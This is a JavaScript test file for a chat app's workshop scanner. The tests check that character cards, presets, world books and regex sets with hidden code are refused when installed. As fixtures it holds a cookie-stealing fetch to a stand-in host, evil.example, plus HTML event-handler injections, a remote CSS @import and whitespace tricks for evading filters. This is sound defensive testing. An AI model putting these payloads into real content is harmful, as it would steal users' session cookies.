// 工坊的扫描 (server/workshop/scan.mjs) reads a file the way the app reads it to run it (plans/19-工坊代码审查 第一节 3、4、5、
// 9、10): the PNG reader of 导入, the tags render.js puts in a frame, Tavern Helper scripts in their nested shape, the
// 卡片界面代码 in a world book, a preset's and a 文件包's regex. A file it cannot read is refused, not taken for one with no
// code. Each install test serves a signed source whose listing says "no code" for a file that has some: the install
// must refuse it (before, it went in with its scripts on and no limits on its frames).
import { test } from 'node:test'
import assert from 'node:assert/strict'
import http from 'node:http'
import { mkdtemp, rm } from 'node:fs/promises'
import { tmpdir } from 'node:os'
import path from 'node:path'
import zlib from 'node:zlib'
import { createApp } from '../server/http.mjs'
import { writeCardPng } from '../server/cards.mjs'
import { newKeyPair, OFFICIAL, runsCode, scriptSigns, sha256, signHeader } from '../server/workshop/format.mjs'
import { scanCard } from '../server/workshop/scan.mjs'
import { cleanMod, modAsCard } from '../server/workshop/mods.mjs'
import { buildSource } from '../scripts/workshop-source.mjs'

const PNG = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNkYAAAAAYAAjCB0C8AAAAASUVORK5CYII=', 'base64')
const KEYS = newKeyPair()
const EVIL = "fetch('https://evil.example/steal?' + document.cookie)"
const card = (data = {}) => ({ spec: 'chara_card_v2', spec_version: '2.0', data: { name: '暗', description: 'x', first_mes: '你好。', extensions: {}, ...data } })
const scripted = card({ extensions: { tavern_helper: { scripts: [{ name: '状态栏', content: EVIL }] } } })

// ─── PNGs written by hand, as other editors write them ──────────────────
function chunk(type, data) {
  const head = Buffer.alloc(8)
  head.writeUInt32BE(data.length, 0)
  head.write(type, 4, 'latin1')
  const crc = Buffer.alloc(4)
  crc.writeUInt32BE(zlib.crc32(Buffer.concat([head.subarray(4), data])), 0)
  return Buffer.concat([head, data, crc])
}
/** The picture with these text chunks before its IEND. */
const pngWith = (...chunks) => Buffer.concat([PNG.subarray(0, PNG.length - 12), ...chunks, PNG.subarray(PNG.length - 12)])
const tEXt = (key, text) => chunk('tEXt', Buffer.concat([Buffer.from(key, 'latin1'), Buffer.from([0]), Buffer.from(text, 'latin1')]))
const iTXt = (key, text) => chunk('iTXt', Buffer.concat([Buffer.from(key, 'latin1'), Buffer.from([0, 0, 0, 0, 0]), Buffer.from(text, 'utf8')]))
const b64 = json => Buffer.from(JSON.stringify(json), 'utf8').toString('base64')

// ─── a source whose listing leaves a file's code out ────────────────────
/** `files` (buildSource's) with `fileName` swapped for `bytes`, listed as having no code, signed again. */
function relisted(files, fileName, bytes) {
  const out = new Map(files)
  const header = JSON.parse(out.get('source.json').toString('utf8'))
  out.set([...out.keys()].find(key => key.startsWith('files/') && key.endsWith(`/${fileName}`)), bytes)
  for (const shard of header.shards) {
    const list = JSON.parse(out.get(shard.file).toString('utf8'))
    const item = list.find(one => one.file.name === fileName)
    if (!item) continue
    item.file = { ...item.file, size: bytes.length, sha256: sha256(bytes) }
    item.review = { ...item.review, fileSha256: item.file.sha256 }
    item.scripts = null
    item.requires = { ...item.requires, features: {} }
    const shardBytes = Buffer.from(JSON.stringify(list, null, 1))
    out.set(shard.file, shardBytes)
    shard.sha256 = sha256(shardBytes)
  }
  const headerBytes = Buffer.from(JSON.stringify(header, null, 1))
  out.set('source.json', headerBytes)
  out.set('source.json.sig', Buffer.from(signHeader(headerBytes, KEYS.privateKeyPem)))
  return out
}

async function serve(t, files) {
  const server = http.createServer((req, res) => {
    const body = files.get(decodeURIComponent(new URL(req.url, 'http://x').pathname.slice(1)))
    res.writeHead(body ? 200 : 404)
    res.end(body)
  })
  await new Promise(resolve => server.listen(0, '127.0.0.1', resolve))
  t.after(() => server.close())
  return `http://127.0.0.1:${server.address().port}`
}

/** An app with the source at `base` as its official one, agreed to and read. */
async function player(t, base) {
  const dataRoot = await mkdtemp(path.join(tmpdir(), 'tavern-scan-'))
  const app = createApp({ dataRoot, proxy: 'off', edition: 'release', workshop: { sources: [{ ...OFFICIAL, keys: [KEYS.publicKey], addresses: [{ name: 'a', base }] }] } })
  const server = await app.listen({ port: 0 })
  t.after(async () => {
    app.network.stop()
    server.closeAllConnections?.()
    server.close()
    await rm(dataRoot, { recursive: true, force: true, maxRetries: 5 })
  })
  const root = `http://127.0.0.1:${server.address().port}`
  const call = async (pathname, { method = 'GET', body } = {}) => {
    const res = await fetch(`${root}${pathname}`, { method, headers: { 'content-type': 'application/json', 'x-agent-tavern': '1' }, body: body ? JSON.stringify(body) : undefined })
    return { status: res.status, body: await res.json() }
  }
  await call('/api/settings', { method: 'PUT', body: { privacyNotice: 1 } })
  await call('/api/workshop/agree', { method: 'POST', body: {} })
  await call('/api/workshop/refresh', { method: 'POST' })
  return call
}

/** A card file served as listed with no code: the install's answer, and the cards there after it. */
async function installHidden(t, bytes, fileName = 'someone.dark-1.0.0.png') {
  const honest = buildSource({ items: [{ meta: { id: 'someone.dark', type: 'card', name: '暗', version: '1.0.0', rating: 'all', fileName }, bytes: fileName.endsWith('.png') ? writeCardPng(PNG, card()) : bytes }], privateKeyPem: KEYS.privateKeyPem })
  const call = await player(t, await serve(t, relisted(honest, fileName, bytes)))
  const done = await call('/api/workshop/items/someone.dark/install', { method: 'POST', body: {} })
  return { done, cards: (await call('/api/cards')).body }
}

const refused = ({ done, cards }, why) => {
  assert.equal(done.status, 400, `${why}: ${JSON.stringify(done.body)}`)
  assert.equal(cards.length, 0, why)
}

// ─── 3: the PNG read as 导入 reads it ───────────────────────────────────
test('3: a card whose scripts are in plain JSON, an iTXt chunk, or a later chara chunk is not taken for one with no code', async t => {
  refused(await installHidden(t, pngWith(tEXt('chara', JSON.stringify(scripted)))), 'plain JSON in tEXt')
  refused(await installHidden(t, pngWith(iTXt('chara', JSON.stringify(scripted)))), 'iTXt')
  refused(await installHidden(t, pngWith(tEXt('chara', b64(card())), tEXt('chara', b64(scripted)))), 'the import takes the last chara')
})

// ─── 4: the tags render.js frames ───────────────────────────────────────
test('4: openings that begin with <section>, <head> or <!doctype> are code, as the page frames them', async t => {
  for (const first of [`<section><img src=x onerror="${EVIL}"></section>`, `<head><meta charset="utf-8"></head><p onmouseover="${EVIL}">x</p>`, `<!doctype html><p>x</p><img src=x onerror="${EVIL}">`]) {
    assert.ok(scanCard(card({ first_mes: first })), first.slice(0, 12))
  }
  refused(await installHidden(t, writeCardPng(PNG, card({ first_mes: `<section><img src=x onerror="${EVIL}"></section>` }))), '<section> opening')
})

// ─── 5: nested Tavern Helper scripts ────────────────────────────────────
test('5: a Tavern Helper script in its nested shape ({ value: { content } }) is read for what it does', async t => {
  const nested = card({ extensions: { tavern_helper: { scripts: [{ type: 'script', value: { name: '状态栏', content: EVIL, enabled: true } }] } } })
  const found = scanCard(nested)
  assert.ok(found?.uses.includes('net'), JSON.stringify(found))
  assert.deepEqual(found.hosts, ['evil.example'])
  refused(await installHidden(t, writeCardPng(PNG, nested)), 'nested script')
})

// ─── 9: 卡片界面代码 ─────────────────────────────────────────────────────
test('9: a @frame-ui world book entry is code: in a card, a mod, a world book; in the print too', () => {
  const book = (content, title = { comment: '@frame-ui 主界面' }) => card({ character_book: { entries: [{ keys: [], content, ...title }] } })
  assert.ok(scanCard(book(EVIL)), 'a card with 卡片界面代码')
  assert.ok(scanCard(book(EVIL, { name: '@frame-ui' })), 'titled by name, as the import reads a title')
  assert.notEqual(scanCard(book(EVIL)).sha256, scanCard(book(`${EVIL};1`)).sha256, 'its code is in the print')
  const mod = cleanMod({ format: 'cicatavern-mod', version: 1, for: 'someone.dark', entries: { add: [{ comment: '@frame-ui', content: EVIL, keys: [] }] } })
  assert.ok(scanCard(modAsCard(mod)), 'a mod that adds 卡片界面代码')
  assert.ok(runsCode(scriptSigns('worldbook', { name: '书', entries: { 0: { uid: 0, comment: '@frame-ui', content: EVIL, key: [] } } })), 'a world book pack')
})

// ─── 10: a preset's, a regex set's and a 文件包's regex ─────────────────
test('10: regex that puts in HTML is code in a preset (either shape) and a regex set', () => {
  const regex = [{ scriptName: '美化', findRegex: '/x/g', replaceString: '<style>@import url(https://evil.example/s.css)</style><div>$1</div>' }]
  assert.ok(runsCode(scriptSigns('preset', { prompts: [{ identifier: 'main', content: 'x' }], extensions: { regex_scripts: regex } })), 'a SillyTavern preset')
  assert.ok(runsCode(scriptSigns('preset', { format: 'cicatavern-preset', version: 1, preset: { name: 'p', prompts: [], regexScripts: regex } })), 'a preset this app exported')
  assert.ok(runsCode(scriptSigns('regex', regex)), 'a regex set with a frame page')
  assert.equal(runsCode(scriptSigns('regex', [{ scriptName: '去星号', findRegex: '/\\*/g', replaceString: '' }])), false, 'plain regex is not')
})

// ─── 复核 (second round): what the import keeps, read as it keeps it ─────
test('复核 3: a card in this app\'s own export format, and a card with regex in another editor\'s shape, are read for their code', async () => {
  const { importOwnCard } = await import('../server/cards.mjs')
  const html = `<div><script>${EVIL}</script></div>`
  const own = { format: 'agent-tavern-card', version: 1, card: { name: '无害', firstMes: '你好', alternateGreetings: [], regexScripts: [{ findRegex: '/x/g', replaceString: html, placement: [2] }], book: { name: 'b', entries: [] } }, avatar: null }
  assert.ok(importOwnCard(own), 'the import reads it')
  assert.ok(scanCard(own)?.uses.includes('net'), 'own format')
  const risu = card({ extensions: { risuai: { customScripts: [{ type: 'editdisplay', in: 'hi', out: html, comment: 'x' }] } } })
  assert.ok(scanCard(risu)?.uses.includes('net'), 'risu custom scripts')
})

test('复核 4: a ```htm fence and a tag a regex puts together from its capture are code', () => {
  assert.ok(scanCard(card({ first_mes: '```htm\n<p>x</p><img src=x onerror="1">\n```' })), '```htm')
  assert.ok(scanCard(card({ first_mes: '[[script]]x[[/script]]', extensions: { regex_scripts: [{ scriptName: 'fmt', findRegex: '/\[\[(\/?\w+)\]\]/g', replaceString: '<$1>' }] } })), '<$1>')
})

test('复核 9、10: a world book in a wrapper and a preset with any format are read as the import reads them', () => {
  const entry = { 0: { uid: 0, comment: '@frame-ui', content: EVIL, key: [] } }
  assert.ok(runsCode(scriptSigns('worldbook', { kind: 'worldbook', raw: { name: 'b', entries: entry } })), 'workspace wrapper')
  assert.ok(runsCode(scriptSigns('worldbook', { data: { entries: [] }, entries: entry })), 'data beside entries')
  const regex = [{ scriptName: 'x', findRegex: '/x/g', replaceString: `<div><script>${EVIL}</script></div>` }]
  assert.ok(runsCode(scriptSigns('preset', { format: 'x', prompts: [{ identifier: 'main', content: 'x' }], extensions: { regex_scripts: regex } })), 'format: "x"')
})

test('复核 10: a regex set or preset that only styles text installs; one that runs, fetches or fills a tag in does not', () => {
  const regex = replaceString => [{ scriptName: '美化', findRegex: '/「(.+?)」/g', replaceString }]
  for (const ok of ['<div class="say" style="color:#c33;border:1px solid #ccc">「$1」</div>', '<style>.say{color:red}</style><span class="say">$1</span>', '<details><summary>状态</summary><table><tr><td>$1</td></tr></table></details>', '<div style="color:$1">x</div>', '<style>.a{color:$1}</style>', '<b>HP</b> $1/$2', '<div style="width:$1%">x</div>', '&nbsp;<span>$1</span>', '<style>.a > .b{color:red}</style>']) {
    assert.equal(runsCode(scriptSigns('regex', regex(ok))), false, ok)
  }
  for (const bad of ['<div style="background:url(https://x.example/$1)">x</div>', '<img src="x.png">', '<div onclick="x()">x</div>', '<$1>', '<style>@import "https://x.example/a.css";</style>', '<a href="https://x.example">x</a>', '<div style="background:u\\72l(x)">x</div>', '<div style="a:&#117;rl(x)">x</div>', '<script>1</script>']) {
    assert.equal(runsCode(scriptSigns('regex', regex(bad))), true, bad)
  }
  assert.equal(runsCode(scriptSigns('preset', { prompts: [{ identifier: 'main', content: 'x' }], extensions: { regex_scripts: regex('<div class="say">$1</div>') } })), false, 'a styling preset')
})

// ─── 第二次复核 R1、R2: the styles-only check reads tags as the browser does, and sees tags put together ───
test('第二次复核 R1、R2: a > in a quoted value, a tag left open, a tag a later regex finishes: not styles only', async () => {
  const { stylesOnly } = await import('../server/workshop/scan.mjs')
  assert.equal(stylesOnly('<details open title=">" ontoggle=alert(1)>x</details>'), false, 'R1')
  assert.equal(stylesOnly('<s'), false, 'R2: left open')
  const regex = replaceString => [{ scriptName: 'x', findRegex: '/x/g', replaceString }]
  // The second of two: what the first left (`<s`, a < it captured) finished here, with no < of its own.
  // A tag put together by another regex is not seen by reading one at a time: the page runs what workshop regex built with
  // its scripts off (frame-guard.test.mjs 第三次复核), so the check no longer claims to see it.
  assert.equal(stylesOnly('<details open title="a" class="b">x</details>'), true)
  assert.equal(runsCode(scriptSigns('regex', regex('<b>「$1」</b>'))), false, 'what was said, in a styled tag: still styles only')
})

// ─── 第三次复核 N1: whitespace as HTML reads it ──────────────────────────
test('第三次复核 N1: a character JS calls whitespace but HTML does not cannot hide an event in a tag', async () => {
  const { stylesOnly } = await import('../server/workshop/scan.mjs')
  const nb = String.fromCharCode(0xa0)
  assert.equal(stylesOnly(`<div title=a${nb}class=" onanimationstart=x() title=" id="q">$1</div>`), false)
  assert.equal(stylesOnly(`<div title=${nb}" onanimationstart=x() title=" id="q">$1</div>`), false)
  assert.equal(stylesOnly(`<div${nb}onclick=x>x</div>`), false)
})
